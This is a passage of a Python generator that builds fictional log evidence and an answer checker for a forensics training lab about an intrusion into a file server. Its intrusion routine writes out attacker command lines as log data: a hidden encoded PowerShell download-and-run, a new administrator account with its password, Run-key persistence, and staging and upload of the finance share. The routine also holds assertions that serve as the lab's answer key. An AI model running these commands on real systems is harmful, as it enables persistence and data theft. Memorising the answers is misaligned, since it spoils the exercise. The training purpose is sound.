        self.console(job)
        self.start(after(nightly, 1.8), SYSTEM32 + 'wbengine.exe', '"C:\\Windows\\system32\\wbengine.exe"',
                   LOCAL_SYSTEM, system, self.services)
        self.start(after(nightly, 3.1), SYSTEM32 + 'vssvc.exe', 'C:\\Windows\\system32\\vssvc.exe', LOCAL_SYSTEM,
                   system, self.services)
        self.logoff(batch, after(nightly, 2466))

        # 1100 UTC: a quota report, which is the one honest reason cmd.exe has to run here.
        report = self.start(clock(6.0002), SYSTEM32 + 'cmd.exe', 'C:\\Windows\\system32\\cmd.exe /c '
                            'C:\\Scripts\\quota-report.cmd', LOCAL_SYSTEM, system, self.schedule)
        self.console(report)
        for share in ('Ops', 'Finance', 'HR', 'Dock'):
            self.start(after(report.begins, 0.3 + 0.4 * len(share)), SYSTEM32 + 'dirquota.exe',
                       f'dirquota quota list /path:D:\\Shares\\{share}', LOCAL_SYSTEM, system, report)
        self.wrote(after(report.begins, 3.3), report, 'C:\\Scripts\\out\\quota-2027-01-08.txt')

        # The administrator, twice, over RDP from the IT network.
        for hours, minutes, desktop in ((9.37, 29, 2), (14.09, 21, 3)):
            session, shell = self.desktop(clock(hours), ADMIN, ADMIN_DESK, desktop, 'Kerberos', '-')
            moment = after(shell.begins, 4)
            self.start(moment, SYSTEM32 + 'ServerManager.exe', '"C:\\Windows\\system32\\ServerManager.exe"',
                       ADMIN, session, shell, 'High', desktop)
            moment = after(moment, dice.span(20, 60))
            self.start(moment, SYSTEM32 + 'mmc.exe',
                       '"C:\\Windows\\system32\\mmc.exe" "C:\\Windows\\system32\\fsrm.msc"',
                       ADMIN, session, shell, 'High', desktop)
            moment = after(moment, dice.span(60, 180))
            prompt = self.start(moment, SYSTEM32 + 'cmd.exe', '"C:\\Windows\\system32\\cmd.exe"', ADMIN, session,
                                shell, 'High', desktop)
            self.console(prompt)
            for line in (('whoami.exe', 'whoami /groups'), ('ipconfig.exe', 'ipconfig /all'), ('quser.exe', 'quser')):
                moment = after(moment, dice.span(8, 50))
                self.start(moment, SYSTEM32 + line[0], line[1], ADMIN, session, prompt, 'High', desktop)
            moment = after(moment, dice.span(15, 60))
            self.net(moment, 'share', ADMIN, session, prompt, 'High', desktop)
            moment = after(moment, dice.span(30, 120))
            self.start(moment, SYSTEM32 + 'notepad.exe', '"C:\\Windows\\system32\\NOTEPAD.EXE" '
                       'C:\\Scripts\\Rotate-ShareLogs.ps1', ADMIN, session, shell, 'Medium', desktop)
            moment = after(moment, dice.span(60, 200))
            typed = self.start(moment, POWERSHELL, '"' + POWERSHELL + '"', ADMIN, session, shell, 'High', desktop)
            self.console(typed)
            self.wrote(after(moment, 0.8), typed,
                       f'C:\\Users\\{ADMIN.name}\\AppData\\Local\\Temp\\__PSScriptPolicyTest_'
                       + dice.words(ps_test, 8) + '.' + dice.words(ps_test, 3) + '.ps1')
            self.start(after(moment, dice.span(40, 160)), SYSTEM32 + 'Taskmgr.exe',
                       '"C:\\Windows\\system32\\taskmgr.exe" /4', ADMIN, session, shell, 'High', desktop)
            leaving = after(clock(hours), minutes * 60)
            self.start(leaving, SYSTEM32 + 'logoff.exe', 'logoff', ADMIN, session, prompt, 'High', desktop)
            self.logoff(session, after(leaving, 1.7))

        # RDP is open to the internet, so the internet tries it. None of this gets in.
        guessers = self.pool[466:489] + [SCANNER]
        for address in guessers:
            moment = eastern('14:25:10') if address == SCANNER else clock(dice.span(0, 23.5))
            capitals = 'ABCDEFGHJKLMNPQRSTUVWXYZ0123456789'
            station = dice.pick(('-', '-', 'WIN-' + dice.words(capitals, 11), 'DESKTOP-' + dice.words(capitals, 7),
                                 'FreeRDP', 'Remmina'))
            for _ in range(8 if address == SCANNER else dice.between(2, 11)):
                name = dice.pick(RDP_GUESSES)
                self.traffic(after(moment, -0.6), self.remote, address, 3389, inbound=True)
                self.refused(moment, name, '', address, station, name == 'administrator')
                moment = after(moment, dice.span(1.1, 6))

    def desktop(self, moment, who, source, desktop, package, station):
        """An RDP logon: the network logon NLA makes first, then the desktop. Returns (session, explorer)."""
        self.traffic(after(moment, -1.37), self.remote, source, 3389, inbound=True)
        first = self.logon(after(moment, -0.87), who, 3, source, str(self.dice.between(49152, 65535)), package,
                           station)
        self.logoff(first, after(moment, 1.4))
        session = self.logon(moment, who, 10, source, '0', 'Negotiate', FS, special=True)
        winlogon = Proc(after(moment, -0.3), SYSTEM32 + 'winlogon.exe', 'winlogon.exe', LOCAL_SYSTEM, self.as_system,
                        self.kernel, desktop=desktop)
        self.procs.append(winlogon)
        self.standing.append(winlogon)
        userinit = self.start(after(moment, 1.62), SYSTEM32 + 'userinit.exe', 'C:\\Windows\\system32\\userinit.exe',
                              who, session, winlogon, 'Medium', desktop)
        shell = self.start(after(moment, 1.93), 'C:\\Windows\\explorer.exe', 'C:\\Windows\\Explorer.EXE', who,
                           session, userinit, 'Medium', desktop)
        self.set_value(after(moment, 2.6), shell,
                       f'HKU\\{who.sid}\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\SessionInfo\\'
                       f'{desktop}\\VirtualDesktops\\CurrentVirtualDesktop', 'Binary Data')
        return session, shell

    # --- the intrusion ---------------------------------------------------------------------------
    def intrusion(self):
        dice = self.dice
        # Whatever is driving this is not on web01: it is tunnelled through it. The address is
        # the web server's and the workstation name is the attacker's own, which is the one
        # thing that tells these logons from the backup job's.
        tries = (('webdeploy', False), ('Administrator', True), ('Administrator', True), ('tbrandt', False))
        for seconds, (name, exists) in zip((0, 29.5, 70.8, 112.3), tries):
            self.refused(after(STORY['knocking'], seconds), name, '', WEB_INSIDE, 'kali', exists)

        arrived = STORY['lateral']
        self.traffic(after(arrived, -0.52), self.kernel, WEB_INSIDE, 5985, inbound=True)
        remote = self.logon(arrived, BACKUP, 3, WEB_INSIDE, str(dice.between(32768, 60999)), 'NTLM', 'kali',
                            special=True)
        host = self.start(after(arrived, 0.71), PARENT, 'C:\\Windows\\system32\\wsmprovhost.exe -Embedding', BACKUP,
                          remote, self.dcom, 'High')
        for seconds, name, line in ((14.8, 'whoami.exe', '"C:\\Windows\\system32\\whoami.exe" /all'),
                                    (32.3, 'HOSTNAME.EXE', '"C:\\Windows\\system32\\HOSTNAME.EXE"'),
                                    (96.1, 'ipconfig.exe', '"C:\\Windows\\system32\\ipconfig.exe" /all'),
                                    (131.5, 'quser.exe', '"C:\\Windows\\system32\\quser.exe"'),
                                    (169.0, 'tasklist.exe', '"C:\\Windows\\system32\\tasklist.exe" /v')):
            self.start(after(arrived, seconds), SYSTEM32 + name, line, BACKUP, remote, host, 'High')
        self.net(after(arrived, 53.9), 'localgroup administrators', BACKUP, remote, host)
        self.traffic(after(arrived, 61.0), self.kernel, WEB_INSIDE, 5985, inbound=True)

        # The one encoded command. It fetches a program, puts it where programs do not live,
        # and starts it. The program calls home once a minute for as long as it lives, which
        # is as long as the remote session does: WinRM takes its children with it when it
        # closes. That is what the Run key and the new account are for.
        began = STORY['powershell']
        stager = self.start(began, POWERSHELL, f'"{POWERSHELL}" -nop -w hidden -enc {ENCODED}', BACKUP, remote, host,
                            'High')
        self.console(stager)
        self.wrote(after(began, 0.81), stager,
                   f'C:\\Users\\{BACKUP.name}\\AppData\\Local\\Temp\\__PSScriptPolicyTest_q0x3mfzk.b1p.ps1')
        self.traffic(after(began, 1.92), stager, STAGER_ADDRESS, 80, name=STAGER)
        self.wrote(after(began, 3.14), stager, DROPPED)
        implant = self.start(after(began, 4.70), DROPPED, f'"{DROPPED}"', BACKUP, remote, stager, 'High')
        closed = after(STORY['run key'], 97.6)

        def beacon(proc, until):
            moment = after(proc.begins, 2.32)
            while moment < until:
                self.traffic(moment, proc, BEACON[0], BEACON[1])
                moment = after(moment, dice.span(57.5, 63.5))
        beacon(implant, closed)

        # Something to come back to: an account, a place in two groups, and a Run key.
        made = STORY['account']
        self.net(after(made, -0.31), f'user {CREATED} Pr1ntM0n-2027! /add', BACKUP, remote, host)
        self.account_event(made, 4720, BACKUP, remote, {
            'PrivilegeList': '-', 'SamAccountName': CREATED, 'DisplayName': '%%1793', 'UserPrincipalName': '-',
            'HomeDirectory': '%%1793', 'HomePath': '%%1793', 'ScriptPath': '%%1793', 'ProfilePath': '%%1793',
            'UserWorkstations': '%%1793', 'PasswordLastSet': '%%1794', 'AccountExpires': '%%1794',
            'PrimaryGroupId': '513', 'AllowedToDelegateTo': '-', 'OldUacValue': '0x0', 'NewUacValue': '0x15',
            'UserAccountControl': '\r\n\t\t%%2080\r\n\t\t%%2082\r\n\t\t%%2084', 'UserParameters': '%%1793',
            'SidHistory': '-', 'LogonHours': '%%1797'})
        self.account_event(after(made, 0.0021), 4722, BACKUP, remote)
        self.account_event(after(made, 0.0118), 4738, BACKUP, remote, {
            'PrivilegeList': '-', 'SamAccountName': '-', 'DisplayName': '-', 'UserPrincipalName': '-',
            'PasswordLastSet': '1/8/2027 10:11:05 PM', 'AccountExpires': '-', 'PrimaryGroupId': '-',
            'OldUacValue': '0x15', 'NewUacValue': '0x10', 'UserAccountControl': '\r\n\t\t%%2048\r\n\t\t%%2050'})
        self.account_event(after(made, 0.0153), 4724, BACKUP, remote)
        self.net(after(made, 13.58), f'localgroup Administrators {CREATED} /add', BACKUP, remote, host)
        self.joined(after(made, 13.91), 'Administrators', 'S-1-5-32-544', BACKUP, remote)
        self.net(after(made, 26.20), f'localgroup "Remote Desktop Users" {CREATED} /add', BACKUP, remote, host)
        self.joined(after(made, 26.52), 'Remote Desktop Users', 'S-1-5-32-555', BACKUP, remote)

        kept = STORY['run key']
        run = 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run'
        registry = self.start(after(kept, -0.27), SYSTEM32 + 'reg.exe', f'"C:\\Windows\\system32\\reg.exe" add {run} '
                              f'/v {RUN_VALUE} /t REG_SZ /d {DROPPED} /f', BACKUP, remote, host, 'High')
        self.set_value(kept, registry, f'{run}\\{RUN_VALUE}', DROPPED)
        self.traffic(after(kept, 31.0), self.kernel, WEB_INSIDE, 5985, inbound=True)
        self.logoff(remote, closed)

        # Then the operator comes in by the front door, as the account that was just made,
        # from the same address that drove the web shell.
        session, shell = self.desktop(STORY['rdp'], NEWCOMER, OPERATOR, 4, 'NTLM', 'kali')
        came = STORY['rdp']
        left = after(came, 913.0)
        # A logon is what a Run key waits for. Explorer starts the program again, and it
        # calls home again until this session ends too.
        again = self.start(after(came, 9.84), DROPPED, f'"{DROPPED}"', NEWCOMER, session, shell, 'Medium', 4)
        beacon(again, left)
        prompt = self.start(after(came, 45.3), SYSTEM32 + 'cmd.exe', '"C:\\Windows\\system32\\cmd.exe"', NEWCOMER,
                            session, shell, 'High', 4)
        self.console(prompt)
        self.net(after(came, 64.2), 'share', NEWCOMER, session, prompt, 'High', 4)
        copy = self.start(after(came, 176.4), SYSTEM32 + 'Robocopy.exe',
                          'robocopy D:\\Shares\\Finance C:\\ProgramData\\PrintMon\\stage /E /R:0 /W:0 /NP /NFL /NDL',
                          NEWCOMER, session, prompt, 'High', 4)
        for place, name in enumerate(SHARED['Finance']):
            self.wrote(after(copy.begins, 0.4 + 0.11 * place), copy, 'C:\\ProgramData\\PrintMon\\stage\\' + name)
        pack = self.start(after(came, 325.0), SYSTEM32 + 'tar.exe', 'tar -a -cf C:\\ProgramData\\PrintMon\\fin.zip '
                          '-C C:\\ProgramData\\PrintMon stage', NEWCOMER, session, prompt, 'High', 4)
        self.wrote(after(pack.begins, 0.6), pack, 'C:\\ProgramData\\PrintMon\\fin.zip')
        send = self.start(after(came, 488.2), DROPPED, f'{DROPPED} --put C:\\ProgramData\\PrintMon\\fin.zip',
                          NEWCOMER, session, prompt, 'High', 4)
        for seconds in (0.9, 2.4, 6.1):
            self.traffic(after(send.begins, seconds), send, BEACON[0], BEACON[1])
        self.start(left, SYSTEM32 + 'logoff.exe', 'logoff', NEWCOMER, session, prompt, 'High', 4)
        self.logoff(session, after(left, 1.9))
        return {'remote': remote, 'desktop': session, 'implant': implant}

    # --- numbers, then lines -------------------------------------------------------------------------
    def written(self):
        dice = self.dice
        number = 0x2c41a3f
        for entry in sorted(self.logons, key=lambda entry: entry.begins):
            number += dice.between(0x1c1, 0x6fff)
            entry.id = f'0x{number:x}'
            born = int(entry.begins.timestamp())
            entry.token = '{8f2c1d5a-%04x-%04x-0000-0020%08x}' % (born >> 16 & 0xffff, born & 0xffff, number)
        for entry in (self.as_system, self.as_network, self.as_local):
            entry.token = '{8f2c1d5a-51d2-6946-0000-0020%08x}' % int(entry.id, 16)
        taken = {proc.pid for proc in self.procs if proc.pid}
        for serial, proc in enumerate(sorted(self.procs, key=lambda proc: proc.begins), 1):
            while proc.pid is None:
                pid = 4 * dice.between(350, 3999)
                if pid not in taken:
                    proc.pid = pid
                    taken.add(pid)
            born = int(proc.begins.timestamp())
            proc.guid = '{8f2c1d5a-%04x-%04x-0000-00%08x00}' % (born >> 16 & 0xffff, born & 0xffff,
                                                                 serial * 0x1d3 + 0x40000)

        def lines(events, channel, provider, first, lag):
            # TimeCreated is when the event was written, to a tenth of a microsecond on a real
            # machine. The few hundred microseconds added here never reorder anything: the
            # order is the order things happened in.
            out, last = [], OPENS
            for place, (moment, _, number, data) in enumerate(sorted(events, key=lambda event: (event[0], event[1]))):
                assert OPENS <= moment < CLOSES, (channel, number, moment)
                written = after(moment, lag * dice.span(0.6, 1.4) + dice.between(1, 289) / 1e6)
                moment = max(written, after(last, 0.000001))
                last = moment
                out.append(json.dumps({'EventID': number, 'TimeCreated': stamp_utc(moment), 'Computer': FS_NAME,
                                       'Channel': channel, 'Provider': provider, 'EventRecordID': first + place,
                                       'EventData': data()}, separators=(',', ':')))
            return out
        return (lines(self.security, 'Security', 'Microsoft-Windows-Security-Auditing', 4812337, 0),
                lines(self.sysmon, 'Microsoft-Windows-Sysmon/Operational', 'Microsoft-Windows-Sysmon', 961205,
                      0.0017))


# ---------------------------------------------------------------------------------------
# README.txt, and the checks that the evidence says what the lab says it says
# ---------------------------------------------------------------------------------------
README = f'''DUNMARROW COLD STORAGE - incident 2027-003 - logs as collected

Two machines, five files, one day. Everything here is read-only. Write your notes and
anything you build in your home directory.

  web/access.log           {WEB}     the web server's access log (nginx, combined format)
  linux/auth.log           {WEB}     sshd, sudo and PAM, as rsyslog wrote them
  linux/syslog             {WEB}     everything else rsyslog wrote: cron, systemd, the firewall
  windows/security.jsonl   {FS}   the Security event log, one JSON event to a line
  windows/sysmon.jsonl     {FS}   the Sysmon log, the same way

THE MACHINES

  {WEB}     {WEB_INSIDE}    the public web site, {SITE}.
                          Web and ssh are both reachable from the internet.
  {FS}   {FS_INSIDE}    the file server, in the {DOMAIN} domain.
                          RDP is reachable from the internet, for a vendor.

  10.20.1.0/24   IT: admin desks, the build server (.40), the uptime monitor (.9)
  10.20.2.0/24   office desks
  10.20.8.0/24   servers: the domain controller (.2), the update server (.5)
  Anything that is not 10.x is the internet.

THE CLOCKS

  {WEB} keeps US Eastern time, which in January is five hours behind UTC (UTC-5).
      access.log prints the offset in every stamp     [08/Jan/2027:14:03:59 -0500]
      auth.log and syslog print no year and no zone   Jan  8 14:03:59
      It is the same clock in all three. The year is 2027.

  {FS} logs in UTC.
      TimeCreated ends in Z                           2027-01-08T19:03:59.123456Z
      Sysmon also has UtcTime inside EventData        2027-01-08 19:03:59.123

  The four stamps above are the same moment.

THE WINDOW

  Every file covers the same 24 hours: Friday 8 January 2027 from 00:00 to 24:00 on
  {WEB}'s clock, which is 05:00 UTC on the 8th to 05:00 UTC on the 9th.

THE JSON

  One event to a line. The top of each has EventID, TimeCreated, Computer, Channel,
  Provider and EventRecordID; EventData holds the fields that event carries, under the
  names Windows gives them. Numbers are numbers and everything else is a string, so
  look at one event before you filter on a field:

      head -1 windows/security.jsonl | jq .

None of this is real. The company, the people and the host names are invented for
training, and the outside addresses are from the blocks reserved for documentation.
'''


def decoded(command_line):
    return base64.b64decode(command_line.split()[-1]).decode('utf-16-le')


def facts(web, auth, system, security, sysmon, found):
    """Read the answers back out of the evidence, the long way round.

    Nothing here trusts the generators above: it parses the lines they wrote, as a cadet
    would. A lab whose evidence does not hold exactly one of each thing a task asks for
    is not written.
    """
    told = {}

    # web: one script under /uploads answers 200 to a query string, and one client asks it.
    asked = [line.split() for line in web if re.search(r'"GET /uploads/\S+\?\S* HTTP', line)]
    answered = [fields for fields in asked if fields[8] == '200']
    assert {fields[6].split('?')[0] for fields in answered} == {SHELL}
    assert {fields[0] for fields in answered} == {OPERATOR}
    assert answered[0][3] == '[08/Jan/2027:20:59:12', answered[0]
    assert not any(SPRAYER in line for line in web)
    requests = sum(1 for line in web if line.startswith(OPERATOR + ' '))
    told['web shell'] = SHELL
    told['who drove it'] = f'{OPERATOR}   ({requests} requests in all)'
    told['first command'] = stamp_utc(STORY['shell'])[:19] + 'Z'

    # auth: who failed most, how many names they tried, and the one logon that worked.
    lines, names = {}, {}
    for line in auth:
        hit = re.search(r'Failed password for (invalid user )?(\S+) from (\S+) port', line)
        if hit:
            _, name, address = hit.groups()
            lines[address] = lines.get(address, 0) + 1
            if name not in names.setdefault(address, []):
                names[address].append(name)
    ranked = sorted(lines.items(), key=lambda item: (-item[1], item[0]))
    (loudest, most), (second, fewer) = ranked[0], ranked[1]
    assert loudest == SPRAYER and most > 2 * fewer, ranked[:3]
    assert max(names, key=lambda address: len(names[address])) == SPRAYER
    assert len(names[SPRAYER]) == len(SPRAY_LIST) and SPRAYED in names[SPRAYER]
    accepted = [line for line in auth if f'from {SPRAYER} ' in line and 'Accepted' in line]
    assert len(accepted) == 1 and f'Accepted password for {SPRAYED} ' in accepted[0]
    assert accepted[0].startswith('Jan  8 21:47:13')
    unknown = sum(1 for name in names[SPRAYER] if name not in ON_WEB01)
    told['spraying address'] = f'{SPRAYER}   ({most} failed lines; next is {second} with {fewer})'
    told['spray begins'] = next(line for line in auth if SPRAYER in line)[:15] + ' on web01'
    told['account it opened'] = SPRAYED
    told['first logon, UTC'] = stamp_utc(STORY['ssh'])[:19].replace('T', ' ')
    told['names sprayed'] = f'{len(names[SPRAYER])}   ({unknown} of them not on web01)'

    # security: one encoded command, one account made, one RDP logon from outside.
    events = [json.loads(line) for line in security]
    seen = [json.loads(line) for line in sysmon]

    def logons(kind=None):
        return [event['EventData'] for event in events if event['EventID'] == 4624
                and kind in (None, event['EventData']['LogonType'])]
    encoded = [event['EventData'] for event in events if event['EventID'] == 4688
               and re.search(r' -e\w* [A-Za-z0-9+/=]{80,}$', event['EventData']['CommandLine'], re.I)]
    assert len(encoded) == 1 and encoded[0]['ParentProcessName'] == PARENT
    assert decoded(encoded[0]['CommandLine']) == SCRIPT and URL in SCRIPT
    made = [event for event in events if event['EventID'] == 4720]
    assert len(made) == 1 and made[0]['EventData']['TargetUserName'] == CREATED
    desktops = [logon for logon in logons(10) if not logon['IpAddress'].startswith('10.')]
    assert len(desktops) == 1 and desktops[0]['IpAddress'] == OPERATOR
    assert desktops[0]['TargetLogonId'] == found['desktop'].id
    assert {logon['IpAddress'] for logon in logons() if not logon['IpAddress'].startswith(('10.', '-'))} == {OPERATOR}
    from_web = [logon for logon in logons() if logon['IpAddress'] == WEB_INSIDE]
    assert [logon['WorkstationName'] for logon in from_web] == ['WEB01', 'kali']
    assert from_web[1]['TargetUserName'] == BORROWED and from_web[1]['TargetLogonId'] == found['remote'].id
    # The three moments the timeline takes from this log are where the checker says they are.
    def when(wanted):
        return [event['TimeCreated'][:19] + 'Z' for event in events if wanted(event)]
    assert when(lambda event: event['EventData'] is from_web[1]) == [stamp_utc(STORY['lateral'])[:19] + 'Z']
    assert when(lambda event: event['EventID'] == 4720) == [stamp_utc(STORY['account'])[:19] + 'Z']
    assert when(lambda event: event['EventData'] is desktops[0]) == [stamp_utc(STORY['rdp'])[:19] + 'Z']
    pid = encoded[0]['NewProcessId']
    told['PowerShell parent'] = PARENT
    told['PowerShell pid'] = f'{pid} in the 4688, {int(pid, 16)} in Sysmon'
    told['what it fetches'] = URL
    told['account created'] = f'{CREATED}   (4720 at {made[0]["TimeCreated"]})'
    told['lateral logon'] = f'{stamp_utc(STORY["lateral"])[:19]}Z  as {BORROWED}, logon id {found["remote"].id}'
    told['RDP logon'] = f'{stamp_utc(STORY["rdp"])[:19]}Z  from {OPERATOR}, logon id {found["desktop"].id}'

    # sysmon: one Run value, one place the dropped program talks to, and three starts of it.
    runs = [event['EventData'] for event in seen if event['EventID'] == 13
            and '\\CurrentVersion\\Run\\' in event['EventData']['TargetObject']]
    assert len(runs) == 1 and runs[0]['TargetObject'].endswith('\\' + RUN_VALUE)
    calls = [(event['EventData']['DestinationIp'], event['EventData']['DestinationPort']) for event in seen
             if event['EventID'] == 3 and event['EventData']['Image'] == DROPPED]
    assert set(calls) == {BEACON}
    started = [leaf(event['EventData']['ParentImage']) for event in seen
               if event['EventID'] == 1 and event['EventData']['Image'] == DROPPED]
    assert started == ['powershell.exe', 'explorer.exe', 'cmd.exe'], started
    told['Run value'] = f'{RUN_VALUE}   (event 13 at {runs[0]["UtcTime"]})'
    told['where it calls'] = f'{BEACON[0]}:{BEACON[1]}   ({len(calls)} connections, from three runs of the program)'

    # The numbers the guide and KEY.md quote. If one of these fails, the evidence moved and
    # a sentence somebody will read out loud is now wrong.
    assert sum(1 for line in web if line.split()[8] == '"-"') == 9                  # guide: "nine lines"
    assert requests == 34                                                           # KEY: "made 34 requests"
    assert sum(1 for line in system if f'SRC={OPERATOR} ' in line) == 16            # KEY: "sixteen probes"
    assert any('message repeated 5 times' in line for line in auth)                 # guide quotes it
    assert lines[BRUTE] == 14 and all(name == 'root' for name in names[BRUTE])      # task 1's solution
    assert len([event for event in events if event['EventID'] == 4625
                and event['EventData']['IpAddress'] == WEB_INSIDE]) == 4              # KEY: "four failed logons"
    assert len(calls) == 25 and pid == '0xf80'                                      # KEY, task 10's solution

    # and nothing that would spoil the guide's examples, or a terminal.
    for name, text in (('web', web), ('auth', auth), ('syslog', system), ('security', security), ('sysmon', sysmon)):
        joined = '\n'.join(text)
        assert joined.isascii(), name
        for address in IN_THE_GUIDE:
            assert not re.search(r'(?<![0-9.])' + re.escape(address) + r'(?![0-9])', joined), (name, address)
    return told


def main():
    pool = outside(Dice(2027))
    web = web_log(Dice(108), pool)
    auth, system = linux_logs(Dice(22), pool)
    server = FileServer(Dice(4624), pool)
    server.ordinary_day()
    found = server.intrusion()
    security, sysmon = server.written()
    told = facts(web, auth, system, security, sysmon, found)
    for folder in ('web', 'linux', 'windows'):
        (FILES / folder).mkdir(parents=True, exist_ok=True)
    for name, lines in (('web/access.log', web), ('linux/auth.log', auth), ('linux/syslog', system),
                        ('windows/security.jsonl', security), ('windows/sysmon.jsonl', sysmon)):
        (FILES / name).write_text('\n'.join(lines) + '\n', encoding='ascii')
    (FILES / 'README.txt').write_text(README, encoding='ascii')
    for path in sorted(path for path in FILES.rglob('*') if path.is_file()):
        body = path.read_bytes()
        print(f'{hashlib.sha256(body).hexdigest()[:12]}  {len(body):>8}  {body.count(10):>5} lines  '
              f'{path.relative_to(FILES)}')
    print()
    for name, value in told.items():
        print(f'  {name:<20} {value}')


if __name__ == '__main__':
    main()
